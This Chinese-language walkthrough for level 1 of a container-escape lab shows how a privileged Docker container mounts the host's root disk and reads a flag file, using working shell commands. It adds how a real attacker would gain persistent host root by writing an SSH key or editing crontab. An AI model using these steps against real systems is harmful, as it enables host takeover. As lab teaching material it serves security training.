# 第 1 关 · 讲解

## 原理：`--privileged` 到底关掉了什么

正常容器靠几层机制和宿主机隔开：capabilities 砍到一小撮、seccomp 挡住危险系统调用、设备 cgroup 不让你碰宿主机设备、挂载受限。`--privileged` 把这些**一次性全放开**：

- 容器能看到并操作宿主机的所有设备，包括根文件系统所在的那块磁盘；
- 几乎所有 capabilities 都在（包括 `CAP_SYS_ADMIN`，`mount` 要用它）；
- 没有默认 seccomp/AppArmor 限制。

容器的 `/` 只是一层 overlay，但宿主机的真实文件系统就躺在那块块设备上。既然我们能看到设备、又有 `mount` 的能力，直接把宿主机磁盘挂进来就行——这不是利用什么漏洞，而是配置本身把门敞开了。

## 利用步骤

1. 确认自己在特权容器里，并找到宿主机磁盘：

   ```bash
   cat /proc/partitions
   ls -l /dev | grep -E 'vd|sd|nvme'
   fdisk -l 2>/dev/null | grep '^Disk /dev'
   ```

   能列出 `/dev/vda` 这类块设备，普通容器是做不到的。

2. 挂载宿主机根文件系统（**要指定类型**，否则常报权限错）：

   ```bash
   mkdir -p /hostfs
   blkid /dev/vda                 # 看一眼文件系统类型，一般 ext4
   mount -t ext4 /dev/vda /hostfs
   ```

3. 读 flag（宿主机整个文件系统现在都在 `/hostfs` 下）：

   ```bash
   cat /hostfs/opt/escape-lab/flags/01
   ```

到这一步你已经能读写宿主机任意文件了——真实攻击里，往 `/hostfs/root/.ssh/authorized_keys` 写个公钥、或改写 crontab，就拿到持久的宿主机 root 了。

## 本地实测

下面这条路径在做这一关时**实际跑通过**（Ubuntu 24.04 宿主、Docker 29.10、runc 1.5、cgroup v1、root 文件系统为 `/dev/vda` ext4）：

- `mount -t ext4 /dev/vda /hostfs` 成功，读到了 flag。
- 坑：alpine 自带的 busybox `mount`、以及不写 `-t ext4` 让系统自己探测，都报 `permission denied`。**明确写文件系统类型**就好了。参考解法 `solve.sh` 里用 `findmnt` 自动探测设备和类型，所以能稳定复现。

不同实验机上设备名可能不一样（OrbStack 里常见是 `/dev/vda`）。用上面的命令现查一下即可；`solve.sh` 会自动探测设备和文件系统类型。

> 说明：本关的利用路径在一台 Ubuntu（Docker 29、runc 1.5、cgroup v1、根分区 ext4）上实测通过。换一台实验机时，一般只是设备名或文件系统类型不同，命令本身不变。
